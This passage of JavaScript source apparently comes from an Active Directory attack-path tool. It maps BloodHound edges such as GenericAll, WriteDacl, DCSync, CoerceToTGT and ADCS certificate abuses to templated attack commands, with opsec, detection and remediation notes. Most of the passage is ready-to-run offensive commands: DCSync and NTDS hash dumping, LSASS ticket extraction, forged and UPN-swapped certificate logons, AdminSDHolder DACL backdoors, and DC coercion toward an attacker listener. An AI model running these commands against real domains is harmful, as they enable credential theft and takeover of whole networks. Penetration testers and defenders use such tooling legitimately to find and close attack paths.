    `certipy auth -pfx administrator_forged.pfx -dc-ip <dc_ip>\n` +
    `# Cleanup: put the old certificates back (repeat -v for each one that was there)\n` +
    `${login(ctx)} set object '${dn}' cACertificate --raw --b64 -v '<certificate_there_now_b64>'`;
}
function pkiWindows(ctx, type) {
  const dn = dnOf(ctx);
  if (type === "EnterpriseCA") {
    return `# Publish a template you can abuse on this CA\n` +
      `Set-ADObject '${dn}' -Add @{certificateTemplates='<template>'}\n` +
      `# Then enroll in it, for example as in ESC1\n` +
      `Certify.exe request --ca '<ca_fqdn>\\${stripDomain(ctx.tgtName)}' --template '<template>' --upn administrator --sid <administrator_sid>\n` +
      `# Cleanup: take the template off the CA again\n` +
      `Set-ADObject '${dn}' -Remove @{certificateTemplates='<template>'}`;
  }
  if (type === "IssuancePolicy") {
    return `# Note the link there now: the next step replaces it\n` +
      `Get-ADObject '${dn}' -Properties msDS-OIDToGroupLink\n` +
      `# Tie the policy to an empty universal group with rights you want; certificates with this policy then carry it (ESC13)\n` +
      `Set-ADObject '${dn}' -Replace @{'msDS-OIDToGroupLink'='<DN of the group>'}\n` +
      `# Cleanup: remove the link (or write the old value back with -Replace if there was one)\n` +
      `Set-ADObject '${dn}' -Clear msDS-OIDToGroupLink`;
  }
  return `# Add your own CA certificate (logons need it in both stores)\n` +
    `certutil -dspublish -f <your_ca>.cer ${type === "RootCA" ? "RootCA" : "NTAuthCA"}\n` +
    `# Then forge a certificate with your CA's key and log in\n` +
    `Certify.exe forge --ca-cert <your_ca_pfx> --upn administrator --sid <administrator_sid>\n` +
    `${pfxLoginWindows("administrator", ctx.tgtDom)}\n` +
    `# Cleanup: pick your certificate in the list this opens, and delete it\n` +
    `certutil -viewdelstore "ldap:///${dn}?cACertificate?base?objectClass=certificationAuthority"`;
}

const PKI_TYPES = new Set(["EnterpriseCA", "RootCA", "NTAuthStore", "IssuancePolicy"]);
const NO_CONTAINER_ABUSE = "# Write access to a plain container gives nothing by itself: its DACL is out of reach and it has no GPO links. Look at the objects inside.";

// fullControl: every step GenericAll gives over the target.
function fullControlLinux(ctx) {
  const type = objectType(ctx);
  if (PKI_TYPES.has(type)) return pkiLinux(ctx, type);
  switch (type) {
    case "Group": return memberLinux(ctx);
    case "Computer": return `${rbcdLinux(ctx)}\n${shadowLinux(ctx)}\n${lapsLinux(ctx)}`;
    case "GMSA": return shadowLinux(ctx);
    case "GPO": return gpoLinux(ctx, stripDomain(ctx.tgtName));
    case "CertTemplate": return templateLinux(ctx, true);
    case "Domain": return `${dcsyncLinux(ctx)}\n${inheritLinux(ctx, "domain")}`;
    case "OU": return `${inheritLinux(ctx, "OU")}\n${gpLinkLinux(ctx)}`;
    case "Site": return gpLinkLinux(ctx);
    case "AdminSDHolder": return `# Add yourself to the DACL of AdminSDHolder; within an hour it is copied to every protected group and account\n` +
      `impacket-dacledit -action write -rights FullControl -principal '${ctx.srcSam}' -target-dn '${dnOf(ctx)}' -dc-host ${ctx.dc} ${as(ctx)}\n` +
      `# Cleanup: remove the ACE again\n` +
      `impacket-dacledit -action remove -rights FullControl -principal '${ctx.srcSam}' -target-dn '${dnOf(ctx)}' -dc-host ${ctx.dc} ${as(ctx)}`;
    case "Container": return inheritLinux(ctx, "container");
    default: return `${shadowLinux(ctx)}\n${kerberoastLinux(ctx)}\n${resetLinux(ctx)}`;
  }
}
function fullControlWindows(ctx) {
  const type = objectType(ctx);
  if (PKI_TYPES.has(type)) return pkiWindows(ctx, type);
  switch (type) {
    case "Group": return memberWindows(ctx);
    case "Computer": return `${rbcdWindows(ctx)}\n${shadowWindows(ctx)}\n${lapsWindows(ctx)}`;
    case "GMSA": return shadowWindows(ctx);
    case "GPO": return gpoWindows(stripDomain(ctx.tgtName));
    case "CertTemplate": return templateWindows(ctx);
    case "Domain": return `${dcsyncWindows(ctx)}\n${inheritWindows(ctx, "domain")}`;
    case "OU": return `${inheritWindows(ctx, "OU")}\n${gpLinkWindows(ctx)}`;
    case "Site": return gpLinkWindows(ctx);
    case "AdminSDHolder": return `# Add yourself to the DACL of AdminSDHolder; within an hour it is copied to every protected group and account\n` +
      `Add-DomainObjectAcl -TargetIdentity '${dnOf(ctx)}' -PrincipalIdentity '${ctx.srcSam}' -Rights All\n` +
      `# Cleanup: remove the ACE again\n` +
      `Remove-DomainObjectAcl -TargetIdentity '${dnOf(ctx)}' -PrincipalIdentity '${ctx.srcSam}' -Rights All`;
    case "Container": return inheritWindows(ctx, "container");
    default: return `${shadowWindows(ctx)}\n${kerberoastWindows(ctx)}\n${resetWindows(ctx)}`;
  }
}

// writeAccess: what GenericWrite gives. It writes attributes, so it cannot change the DACL, reset a
// password, read LAPS or replicate the domain.
function writeAccessLinux(ctx) {
  switch (objectType(ctx)) {
    case "Computer": return `${rbcdLinux(ctx)}\n${shadowLinux(ctx)}`;
    case "CertTemplate": return templateLinux(ctx, false);
    case "Domain": case "OU": return gpLinkLinux(ctx);
    case "Container": case "AdminSDHolder": return NO_CONTAINER_ABUSE;
    case "User": case "Object": return `${shadowLinux(ctx)}\n${kerberoastLinux(ctx)}`;
    default: return fullControlLinux(ctx);
  }
}
function writeAccessWindows(ctx) {
  switch (objectType(ctx)) {
    case "Computer": return `${rbcdWindows(ctx)}\n${shadowWindows(ctx)}`;
    case "Domain": case "OU": return gpLinkWindows(ctx);
    case "Container": case "AdminSDHolder": return NO_CONTAINER_ABUSE;
    case "User": case "Object": return `${shadowWindows(ctx)}\n${kerberoastWindows(ctx)}`;
    default: return fullControlWindows(ctx);
  }
}

// grantLinux and grantWindows: a right over the DACL is first turned into full control (or DCSync, on a
// domain), then used, then taken back.
function grantLinux(ctx, title, last = "") {
  if (objectType(ctx) === "AdminSDHolder") return fullControlLinux(ctx) + last;
  const domain = ctx.tgtKind === "Domain";
  const tgt = targetIdentity(ctx);
  const imp = (action) => `impacket-dacledit -action ${action} -rights ${domain ? "DCSync" : "FullControl"} -principal '${ctx.srcSam}' ${impacketTargetFlag(ctx)} -dc-host ${ctx.dc} ${as(ctx)}`;
  const bloody = (verb) => `${login(ctx)} ${verb} ${domain ? `dcsync '${ctx.srcSam}'` : `genericAll '${tgt}' '${ctx.srcSam}'`}`;
  return `# ${title}\n` +
    `${bloody("add")}\n` +
    `# Or with Impacket:\n` +
    `${imp("write")}\n` +
    `${domain ? dcsyncLinux(ctx) : fullControlLinux(ctx)}\n` +
    `# Cleanup: remove the ACE you added\n` +
    `${bloody("remove")}\n` +
    `# Or with Impacket:\n` +
    `${imp("remove")}${last}`;
}
function grantWindows(ctx, title, last = "") {
  if (objectType(ctx) === "AdminSDHolder") return fullControlWindows(ctx) + last;
  const domain = ctx.tgtKind === "Domain";
  const acl = (verb) => `${verb}-DomainObjectAcl -TargetIdentity '${targetIdentity(ctx)}' -PrincipalIdentity '${ctx.srcSam}' -Rights ${domain ? "DCSync" : "All"}`;
  return `# ${title}\n` +
    `${acl("Add")}\n` +
    `${domain ? dcsyncWindows(ctx) : fullControlWindows(ctx)}\n` +
    `# Cleanup: remove the ACE you added\n` +
    `${acl("Remove")}${last}`;
}

function ownerLinux(ctx) {
  return `# Step 1: Take ownership (note the owner it prints, to put it back later)\n` +
    `${login(ctx)} set owner '${targetIdentity(ctx)}' '${ctx.srcSam}'\n` +
    `# Or with Impacket:\n` +
    `impacket-owneredit -action write -new-owner '${ctx.srcSam}' ${impacketTargetFlag(ctx)} -dc-host ${ctx.dc} ${as(ctx)}`;
}

const GIVE_BACK = "give the object back to its old owner (as an admin: other accounts can only make themselves the owner)";
const giveBackLinux = (ctx) => `${login(ctx)} set owner '${targetIdentity(ctx)}' '<original_owner>'`;
const ownerWindows = (ctx, who) => `Set-DomainObjectOwner -Identity '${targetIdentity(ctx)}' -OwnerIdentity '${who}'`;
// PowerView does not print the old owner when it sets a new one, so read it first.
const readOwnerWindows = (ctx) => `# Note the owner the target has now (PowerView)\n` +
  `Get-DomainObject -Identity '${targetIdentity(ctx)}' -SecurityMasks Owner\n`;

function enrollLinux({ srcSam, tgtName, dom }) {
  return `# Request a certificate using the enrollment right\n` +
    `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '<ca_name>' -template '${stripDomain(tgtName)}'`;
}
function enrollWindows({ tgtName }) {
  return `# Request a certificate via Certify 2.0\n` +
    `Certify.exe request --ca '<ca_fqdn>\\<ca>' --template '${stripDomain(tgtName)}'`;
}

// pfxLoginWindows logs in with a certificate that Certify 2.0 printed. It prints a PFX in base64, which
// Rubeus takes as it is, so nothing has to be converted.
function pfxLoginWindows(user, dom) {
  return `# Log in with that PFX (a file, or the base64 text Certify prints); this also shows the account's NT hash\n` +
    `Rubeus.exe asktgt /user:${user} /domain:${dom} /certificate:<pfx_base64> /getcredentials /show /ptt`;
}

// upnSwapLinux and upnSwapWindows are the shared steps of ESC9, ESC10 and ESC16: give an account you
// control a Tier-0 name, enroll as it, and put the name back before logging in. With the name still
// in place the DC would find the victim, not the Tier-0 account.
function upnSwapLinux({ dom, tgtDom }, template) {
  const me = `-u '<attacker>@${dom}' -p '<pass>' -dc-ip <dc_ip>`;
  return `# Step 1: Take over the victim account and get its NT hash\n` +
    `certipy shadow auto ${me} -account '<victim>'\n` +
    `# Step 2: Note the UPN the victim has now\n` +
    `certipy account read ${me} -user '<victim>'\n` +
    `# Step 3: Change the victim's UPN to the account you want\n` +
    `certipy account update ${me} -user '<victim>' -upn Administrator\n` +
    `# Step 4: Enroll as the victim (a template that needs a mail address fails until the victim has one)\n` +
    `certipy req -u '<victim>@${dom}' -hashes ':<victim_nt>' -dc-ip <dc_ip> -ca '<ca>' -template '${template}'\n` +
    `# Step 5: Put the old UPN back before you log in (-upn '' if there was none)\n` +
    `certipy account update ${me} -user '<victim>' -upn '<old_upn>'\n` +
    `# Step 6: Log in with the certificate\n` +
    `certipy auth -pfx administrator.pfx -domain ${tgtDom} -dc-ip <dc_ip>`;
}
function upnSwapWindows({ dom, tgtDom }, template) {
  return `# Step 1: Take over the victim account with a shadow credential\n` +
    `Whisker.exe add /target:<victim>\n` +
    `# Step 2: Log in as the victim with the certificate and password Whisker printed\n` +
    `Rubeus.exe asktgt /user:<victim> /domain:${dom} /certificate:<victim_pfx_base64> /password:<pfx_password> /ptt\n` +
    `# Step 3: Note the UPN the victim has now (PowerView)\n` +
    `Get-DomainObject -Identity '<victim>' -Properties userprincipalname\n` +
    `# Step 4: From a shell that can write to the victim, change its UPN to the account you want\n` +
    `Set-DomainObject -Identity '<victim>' -Set @{userprincipalname='Administrator'}\n` +
    `# Step 5: Enroll as the victim\n` +
    `Certify.exe request --ca '<ca_fqdn>\\<ca>' --template '${template}'\n` +
    `# Step 6: Put the old UPN back before you log in (-Clear userprincipalname if there was none)\n` +
    `Set-DomainObject -Identity '<victim>' -Set @{userprincipalname='<old_upn>'}\n` +
    pfxLoginWindows("Administrator", tgtDom) + `\n` +
    `# Cleanup: remove the shadow credential\n` +
    `Whisker.exe remove /target:<victim> /deviceid:<device_id>`;
}

// A BadSuccessor edge ends at the domain for whoever can make such a link, and runs from the dMSA to
// the account for a link that exists.
const linkedDMSA = (srcKind, tgtKind) => srcKind === "GMSA" && tgtKind !== "Domain";

// partnerDomain is where a trust edge starts: its krbtgt key signs the ticket and its accounts log in.
const partnerDomain = ({ srcKind, srcName }) => srcKind === "Domain" ? stripDomain(srcName).toLowerCase() : "<src_domain>";

// SQL_STATE shows the options that the xp_cmdshell steps change. sys.configurations lists them even
// while advanced options are hidden.
const SQL_STATE = "SELECT name, value_in_use FROM sys.configurations WHERE name IN ('show advanced options', 'xp_cmdshell')";

export const EDGE_INTEL = {
  GetChanges: {
    category: "ACL Abuse",
    mitre: "T1003.006 (DRSUAPI Replication Privilege)",
    summary: "Principal holds DS-Replication-Get-Changes on the Domain object. Combined with GetChangesAll (or GetChangesInFilteredSet for RODC), enables full DCSync.",
    linuxAbuse: ({ srcSam, dom, dc }) =>
      `# Needs both GetChanges and GetChangesAll on the domain root for full NTDS dump\n` +
      `impacket-secretsdump '${dom}/${srcSam}:<pass>'@${dc} -just-dc-ntlm`,
    windowsAbuse: ({ tgtDom: dom }) =>
      `# Needs both GetChanges and GetChangesAll on the domain root\n` +
      `lsadump::dcsync /domain:${dom} /user:krbtgt`,
    opsec: "Single GetChanges ACE alone cannot replicate secrets without GetChangesAll; when combined, logs Event ID 4662 (1131f6ad / 1131f6aa).",
    remediation: "Audit domain root replication ACEs and revoke DS-Replication-Get-Changes from non-DC accounts.",
    references: ["BloodHound CE Edge: GetChanges"]
  },

  GetChangesAll: {
    category: "ACL Abuse",
    mitre: "T1003.006 (DRSUAPI Replication Privilege)",
    summary: "Principal holds DS-Replication-Get-Changes-All on the Domain object, permitting secret replication alongside GetChanges.",
    linuxAbuse: ({ srcSam, dom, dc }) =>
      `# Needs both GetChanges and GetChangesAll on the domain root for full NTDS dump\n` +
      `impacket-secretsdump '${dom}/${srcSam}:<pass>'@${dc} -just-dc-ntlm`,
    windowsAbuse: ({ tgtDom: dom }) =>
      `# Needs both GetChanges and GetChangesAll on the domain root\n` +
      `lsadump::dcsync /domain:${dom} /user:Administrator`,
    opsec: "Generates DRSUAPI GetNCChanges Event ID 4662 with GUID 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2.",
    remediation: "Revoke DS-Replication-Get-Changes-All from non-Domain Controller principals on domain root.",
    references: ["BloodHound CE Edge: GetChangesAll"]
  },

  AdminTo: {
    category: "Privilege & Execution",
    mitre: "T1021.002 (SMB / Windows Admin Shares)",
    summary: "Principal has local Administrator rights on the target computer, enabling remote command execution, SAM/LSA/LSASS credential harvesting, and token theft.",
    linuxAbuse: ({ srcSam, tgtName, dom }) => {
      const host = stripDomain(tgtName);
      return `# Dump local SAM/LSA secrets or run SMB/WMI shell\n` +
        `nxc smb ${host} -u '${srcSam}' -p '<pass>' -d ${dom} --sam --lsa\n` +
        `impacket-secretsdump '${dom}/${srcSam}:<pass>'@${host}\n` +
        `impacket-wmiexec '${dom}/${srcSam}:<pass>'@${host}`;
    },
    windowsAbuse: ({ tgtName }) => {
      const host = stripDomain(tgtName);
      return `# Remote execution / credential harvest\nPsExec.exe \\\\${host} -s cmd.exe\nInvoke-Command -ComputerName ${host} -ScriptBlock { whoami }`;
    },
    opsec: "Remote execution creates service installation Event ID 7045 / 4697 (PsExec/smbexec) or WMI process spawn Event ID 4688; prefer wmiexec/dcomexec or DPAPI/LSA reads over noisy service binaries.",
    remediation: "Remove broad domain groups from local Administrators using Restricted Groups / LAPS and enforce Tier-based workstation segregation.",
    references: ["BloodHound CE Edge: AdminTo", "MITRE ATT&CK T1021.002"]
  },

  CanRDP: {
    category: "Remote Access",
    mitre: "T1021.001 (Remote Desktop Protocol)",
    summary: "Principal belongs to Remote Desktop Users or holds RDP logon permission on the target host.",
    linuxAbuse: ({ srcSam, tgtName, dom }) =>
      `# Connect over RDP with password\n` +
      `xfreerdp3 /v:${stripDomain(tgtName)} /u:'${srcSam}' /d:${dom} /p:'<pass>' /cert:ignore\n` +
      `# Or Pass-the-Hash (Restricted Admin mode):\nxfreerdp3 /v:${stripDomain(tgtName)} /u:'${srcSam}' /d:${dom} /pth:<nt_hash>`,
    windowsAbuse: ({ srcSam, tgtName, dom }) =>
      `# Open an interactive Remote Desktop session\n` +
      `mstsc.exe /v:${stripDomain(tgtName)}\n` +
      `# Or with the NT hash: in Mimikatz as a local admin, if the target allows Restricted Admin mode\n` +
      `sekurlsa::pth /user:${srcSam} /domain:${dom} /ntlm:<nt_hash> /run:"mstsc.exe /restrictedadmin"`,
    opsec: "Interactive RDP generates Logon Type 10 (Event ID 4624) and TerminalServices Session Manager events (Event ID 21/25).",
    remediation: "Restrict Remote Desktop Users to dedicated jumpbox/server administration groups and require NLA + Tiered MFA.",
    references: ["BloodHound CE Edge: CanRDP"]
  },

  CanPSRemote: {
    category: "Remote Access",
    mitre: "T1021.006 (Windows Remote Management)",
    summary: "Principal holds WinRM / PowerShell Remoting execution privileges on the target computer.",
    linuxAbuse: ({ srcSam: sam, tgtName, dom, tgtDom }) => {
      const srcSam = dom === tgtDom ? sam : `${dom}\\${sam}`;
      return `# Interactive WinRM shell\n` +
      `evil-winrm -i ${stripDomain(tgtName)} -u '${srcSam}' -p '<pass>'\n` +
      `# Or with the NT hash\n` +
      `evil-winrm -i ${stripDomain(tgtName)} -u '${srcSam}' -H '<nt_hash>'\n` +
      `# Or run a single command via NetExec\n` +
      `nxc winrm ${stripDomain(tgtName)}${nxcDomain({ dom, tgtDom })} -u '${sam}' -p '<pass>' -X whoami`;
    },
    windowsAbuse: ({ srcSam, tgtName, dom }) => {
      const cred = `-Credential '${dom}\\${srcSam}'`;
      return `# Open a remote PowerShell session (leave out -Credential if you already run as that account)\n` +
        `Enter-PSSession -ComputerName '${stripDomain(tgtName)}' ${cred}\n` +
        `# Or run a single command\n` +
        `Invoke-Command -ComputerName '${stripDomain(tgtName)}' ${cred} -ScriptBlock { whoami }`;
    },
    opsec: "Generates WinRM Event IDs 91/168 and PowerShell ScriptBlock Logging (Event ID 4104).",
    remediation: "Restrict Remote Management Users group and enforce JEA (Just Enough Administration) endpoints.",
    references: ["BloodHound CE Edge: CanPSRemote"]
  },

  ExecuteDCOM: {
    category: "Remote Access",
    mitre: "T1021.003 (Distributed Component Object Model)",
    summary: "Principal is allowed to instantiate DCOM objects remotely on the target host for lateral movement.",
    linuxAbuse: ({ srcSam, tgtName, dom }) =>
      `# Execute commands remotely over DCOM (MMC20)\n` +
      `impacket-dcomexec '${dom}/${srcSam}:<pass>'@${stripDomain(tgtName)} -object MMC20`,
    windowsAbuse: ({ tgtName }) =>
      `# Invoke ExecuteShellCommand via remote DCOM\n` +
      `$com = [Type]::GetTypeFromProgID("MMC20.Application","${stripDomain(tgtName)}"); $obj = [Activator]::CreateInstance($com); $obj.Document.ActiveView.ExecuteShellCommand("cmd.exe",$null,"/c whoami","7")`,
    opsec: "Spawns child processes from mmc.exe / wmiprvse.exe / dllhost.exe under Logon Type 3 (Network).",
    remediation: "Remove unauthorized principals from Distributed COM Users and tighten DCOM launch/activation permissions via Component Services.",
    references: ["BloodHound CE Edge: ExecuteDCOM"]
  },

  HasSession: {
    category: "Session Harvest",
    mitre: "T1550 / T1003.001 (Credential & Token Harvesting)",
    summary: "Privileged user currently maintains an active logon session on this host. Compromising local Admin on the host exposes cached credentials or Kerberos TGTs.",
    linuxAbuse: ({ srcName, tgtName, tgtKind, dom }) => {
      const host = stripDomain(tgtKind === "Computer" ? tgtName : srcName);
      return `# Dump LSASS memory / Kerberos tickets if admin on ${host}:\n` +
        `nxc smb ${host} -u '<admin>' -p '<pass>' -d ${dom} -M lsassy\n` +
        `nxc smb ${host} -u '<admin>' -p '<pass>' -d ${dom} -M nanodump`;
    },
    windowsAbuse: () =>
      `# On target host as local Admin:\nRubeus.exe dump /nowrap\nmimikatz.exe "privilege::debug" "sekurlsa::tickets /export"`,
    opsec: "LSASS process access (Sysmon Event ID 10 -> lsass.exe) triggers EDR detections quickly; prefer credential delegation or DPAPI decryption when possible.",
    remediation: "Prevent Tier-0 principals from logging onto Tier-1/Tier-2 hosts, enable Credential Guard, and place admins in Protected Users.",
    references: ["BloodHound CE Edge: HasSession"]
  },

  AllExtendedRights: {
    category: "ACL Abuse",
    mitre: "T1098 / T1003.006 (All Extended Rights Manipulation)",
    summary: "Principal possesses All-Extended-Rights over the target (Password Reset on users, DCSync on domain, Certificate-Enrollment on templates, LAPS read on computers).",
    linuxAbuse: (ctx) => {
      if (ctx.tgtKind === "Domain") return dcsyncLinux(ctx);
      if (ctx.tgtKind === "Computer") return lapsLinux(ctx);
      if (ctx.tgtKind === "CertTemplate") return enrollLinux(ctx);
      return resetLinux(ctx);
    },
    windowsAbuse: (ctx) => {
      if (ctx.tgtKind === "Domain") return dcsyncWindows(ctx);
      if (ctx.tgtKind === "Computer") return lapsWindows(ctx);
      if (ctx.tgtKind === "CertTemplate") return enrollWindows(ctx);
      return resetWindows(ctx);
    },
    opsec: "Generates Event ID 4724 (password reset) or Event ID 4662 (DRSUAPI replication / LAPS read).",
    remediation: "Replace All-Extended-Rights ACE with explicit minimal rights (if any).",
    references: ["BloodHound CE Edge: AllExtendedRights"]
  },

  WriteAccountRestrictions: {
    category: "ACL Abuse",
    mitre: "T1098 (RBCD Attribute Manipulation)",
    summary: "Permits writing msDS-AllowedToActOnBehalfOfOtherIdentity on the target computer to execute Resource-Based Constrained Delegation (RBCD).",
    linuxAbuse: (ctx) => rbcdLinux(ctx),
    windowsAbuse: (ctx) => rbcdWindows(ctx),
    opsec: "Triggers Event ID 4741 (machine account created) + 5136 (msDS-AllowedToActOnBehalfOfOtherIdentity) + 4769 S4U2Proxy.",
    remediation: "Set ms-DS-MachineAccountQuota = 0 and revoke msDS-AllowedToActOnBehalfOfOtherIdentity write ACEs.",
    references: ["BloodHound CE Edge: WriteAccountRestrictions"]
  },

  UnconstrainedDelegation: {
    category: "Delegation",
    mitre: "T1558 (Kerberos TGT Capture via Unconstrained Delegation)",
    summary: "Computer trusts incoming Kerberos TGT forwarding (TRUSTED_FOR_DELEGATION). Coercing a DC or Tier-0 principal to authenticate leaks a forwardable Tier-0 TGT in LSASS.",
    linuxAbuse: ({ tgtName, dc }) =>
      `# Terminal 1: Listen for coerced Kerberos TGT with the computer's AES key\n` +
      `krbrelayx.py -aesKey <aes256_key>\n` +
      `# Terminal 2: Coerce Domain Controller toward ${stripDomain(tgtName)}\n` +
      `nxc smb ${dc} -u '<user>' -p '<pass>' -M coerce_plus -o LISTENER=${stripDomain(tgtName)}`,
    windowsAbuse: () =>
      `# Capture incoming TGTs on the unconstrained host:\nRubeus.exe monitor /interval:5 /nowrap`,
    opsec: "RPC coercion traffic (MS-EFSR / MS-RPRN) followed by Event ID 4769/4624 forwarding a DC TGT to a workstation/member server.",
    remediation: "Disable TrustedForDelegation on non-DC hosts and replace with Constrained Delegation (without Protocol Transition where unneeded).",
    references: ["BloodHound CE Edge: UnconstrainedDelegation"]
  },

  CoerceToTGT: {
    category: "Delegation",
    mitre: "T1558 / T1187 (Coerce a DC to an unconstrained-delegation host, capture its TGT)",
    summary: "The source is trusted for unconstrained delegation. Coercing a domain controller to authenticate to it (PrinterBug, PetitPotam) leaves the DC's forwardable TGT in its memory, which is enough to DCSync the domain.",
    linuxAbuse: ({ srcSam, srcKind, dom, dc, homeDC }) => {
      const me = `-u '${dom}\\${srcSam}' -p 'aad3b435b51404eeaad3b435b51404ee:<nt_hash>'`;
      const spn = (flags) => `addspn.py ${me} -t '${srcSam}' -T samname -s 'HOST/<listener>.${dom}'${flags} ${homeDC}`;
      const dns = (action) => `dnstool.py ${me} -r '<listener>.${dom}' -a ${action} -d <attacker_ip> ${homeDC}`;
      // A computer may add names under its own domain to itself; a user needs rights on its own SPN.
      const own = srcKind === "Computer" ? " --additional" : "";
      // Tickets for a computer are encrypted with its AES key; a user account may have RC4 only.
      const key = srcKind === "Computer" ? "-aesKey <aes256_key>" : "-hashes 'aad3b435b51404eeaad3b435b51404ee:<nt_hash>'";
      return `# Give ${srcSam} an SPN for a new host name (krbrelayx tools)\n${spn(own)}\n` +
        `# Point that name at your listener in DNS\n${dns("add")}\n` +
        `# Terminal 1: Listen with ${srcSam}'s keys for coerced Kerberos TGTs\n` +
        `krbrelayx.py ${key}\n` +
        `# Terminal 2: Coerce the DC toward that name\n` +
        `coercer coerce -t ${dc} -l '<listener>.${dom}' -u '<user>' -p '<pass>' -d ${dom}\n` +
        `# Or with the printer bug alone\n` +
        `printerbug.py '${dom}/<user>:<pass>@${dc}' '<listener>.${dom}'\n` +
        `# DCSync with the DC's ticket that krbrelayx saved\n` +
        `KRB5CCNAME='<dc_tgt>.ccache' impacket-secretsdump -k -no-pass ${dc} -just-dc-ntlm\n` +
        `# Cleanup: remove the DNS record\n${dns("remove")}\n` +
        `# Cleanup: remove the SPN\n${spn(`${own} --remove`)}`;
    },
    windowsAbuse: ({ srcName, srcKind, tgtDom, dc }) => {
      const host = srcKind === "Computer" ? stripDomain(srcName) : "<unconstrained_host>";
      return `# Capture incoming TGTs, as an administrator on the unconstrained host\n` +
        `Rubeus.exe monitor /interval:5 /nowrap /targetuser:<dc_name$>\n` +
        `# Coerce the DC toward it, from any machine\n` +
        `SpoolSample.exe ${dc} ${host}\n` +
        `# Inject the captured TGT\n` +
        `Rubeus.exe ptt /ticket:<dc_tgt>\n${dcsyncWindows({ tgtDom })}`;
    },
    opsec: "Coercion RPC (MS-RPRN / MS-EFSR) from the attacker host, then a DC computer-account TGT forwarded to a non-DC (Event ID 4769 / 4624).",
    remediation: "Remove unconstrained delegation from non-DC accounts and hosts; add Tier-0 accounts to Protected Users; disable the Print Spooler on DCs.",
    references: ["BloodHound CE Edge: CoerceToTGT"]
  },

  HasShadowPrincipal: {
    category: "Identity",
    mitre: "T1098 (Account Manipulation)",
    summary: "The source is a member of a PAM shadow principal that carries the target's SID, so its Kerberos tickets hold the target's rights without group membership.",
    linuxAbuse: ({ srcSam, dom }) =>
      `# Authenticate as ${srcSam}; the PAC carries the shadow SID\n` +
      `getTGT.py '${dom}/${srcSam}:<pass>' -dc-ip <dc_ip>`,
    windowsAbuse: () =>
      `# Inspect Shadow Principal mappings in the Configuration partition\n` +
      `Get-ADObject -SearchBase "CN=Shadow Principal Configuration,CN=Services,$((Get-ADRootDSE).configurationNamingContext)" -Filter * -Properties member,msDS-ShadowPrincipalSid`,
    opsec: "Ordinary logons by the source. The membership does not show in reviews of the privileged group.",
    remediation: "Remove members that are not approved, and use time-limited membership for the rest.",
    references: ["Microsoft [MS-ADTS] 3.1.1.9.2: Privileged Access Management Optional Feature"]
  },

  HasSIDHistory: {
    category: "Identity",
    mitre: "T1134.005 (Access Token Manipulation: SID-History Injection)",
    summary: "The source carries the target's SID in sIDHistory, so every Kerberos ticket it gets includes that SID and all of its rights.",
    linuxAbuse: ({ srcSam, dom, dc }) =>
      `# Authenticate as ${srcSam}; the PAC carries the historical SID\n` +
      `nxc smb ${dc} -u '${srcSam}' -p '<pass>' -d ${dom}`,
    windowsAbuse: ({ srcSam }) =>
      `# Inspect sIDHistory on the source account\n` +
      `Get-ADUser '${srcSam}' -Properties sIDHistory`,
    opsec: "Ordinary logons by the source; no special event beyond normal authentication.",
    remediation: "Clear sIDHistory once a migration is finished and keep SID filtering enabled on trusts.",
    references: ["BloodHound CE Edge: HasSIDHistory"]
  },

  DCSync: {
    category: "ACL Abuse",
    mitre: "T1003.006 (OS Credential Dumping: DCSync)",
    summary: "Principal holds DS-Replication-Get-Changes and DS-Replication-Get-Changes-All on the Domain object, permitting full NTDS.dit credential replication via DRSUAPI.",
    linuxAbuse: ({ srcSam, dom, dc }) =>
      `# Impacket secretsdump (dump krbtgt & all hashes)\n` +
      `impacket-secretsdump '${dom}/${srcSam}:<pass>'@${dc} -just-dc-ntlm`,
    windowsAbuse: ({ tgtDom: dom }) =>
      `# Mimikatz DCSync\nlsadump::dcsync /domain:${dom} /user:krbtgt\nlsadump::dcsync /domain:${dom} /user:Administrator`,
    opsec: "Generates DRSUAPI GetNCChanges replication requests from a non-DC IP. Triggers Event ID 4662 (1131f6ad / 1131f6aa GUID access on domainDNS) and network IDS alerts for DRSUAPI from workstations.",
    remediation: "Remove DS-Replication-Get-Changes(-All) and Replicating Directory Changes In Filtered Set ACEs from non-DC accounts on the domain root.",
    references: ["BloodHound CE Edge: DCSync", "MITRE ATT&CK T1003.006"]
  },

  GenericAll: {
    category: "ACL Abuse",
    mitre: "T1098 / T1222 (Account & DACL Manipulation)",
    summary: "Full control over the target object. Exact exploitation depends on target object type (Group: AddMember, User: Shadow Credentials / Targeted Kerberoast / Password Reset, Computer: RBCD, GPO: Task Injection, CertTemplate: ESC4, Domain: DCSync).",
    linuxAbuse: (ctx) => fullControlLinux(ctx),
    windowsAbuse: (ctx) => fullControlWindows(ctx),
    opsec: "Attribute and DACL changes trigger Event ID 5136 (Directory Service Changes) and 4662. Prefer Shadow Credentials over password reset on active accounts to preserve user sessions.",
    remediation: "Remove GenericAll ACE for non-Tier-0 principals and delegate only scoped attributes where operationally required.",
    references: ["BloodHound CE Edge: GenericAll", "MITRE ATT&CK T1098"]
  },

  WriteDacl: {
    category: "ACL Abuse",
    mitre: "T1222.001 (Windows File & Directory / AD Permissions Modification)",
    summary: "Allows modifying the target object's DACL to grant GenericAll, DCSync, AddMember, or Enrollment permissions to an attacker-controlled account.",
    linuxAbuse: (ctx) => grantLinux(ctx, ctx.tgtKind === "Domain" ? "Give yourself the DCSync rights" : "Give yourself full control of the target"),
    windowsAbuse: (ctx) => grantWindows(ctx, ctx.tgtKind === "Domain" ? "Give yourself the DCSync rights (PowerView)" : "Give yourself full control of the target (PowerView)"),
    opsec: "Triggers Event ID 5136 (ntSecurityDescriptor attribute modified) and Event ID 4670 (Permissions on an object were changed).",
    remediation: "Revoke WriteDacl permission for non-Tier-0 principals and audit AdminSDHolder protected objects.",
    references: ["BloodHound CE Edge: WriteDacl", "MITRE ATT&CK T1222.001"]
  },

  WriteOwner: {
    category: "ACL Abuse",
    mitre: "T1222.001 (Take Ownership & Modify DACL)",
    summary: "Permits changing the target object's Owner SID. As object owner, the attacker gains implicit WRITE_DAC rights to assign full control.",
    linuxAbuse: (ctx) =>
      `${ownerLinux(ctx)}\n` +
      grantLinux(ctx, "Step 2: As the owner, give yourself the rights you need",
        `\n# Cleanup: ${GIVE_BACK}\n${giveBackLinux(ctx)}`),
    windowsAbuse: (ctx) =>
      `${readOwnerWindows(ctx)}# Step 1: Take ownership of the target (PowerView)\n${ownerWindows(ctx, ctx.srcSam)}\n` +
      grantWindows(ctx, "Step 2: As the owner, give yourself the rights you need",
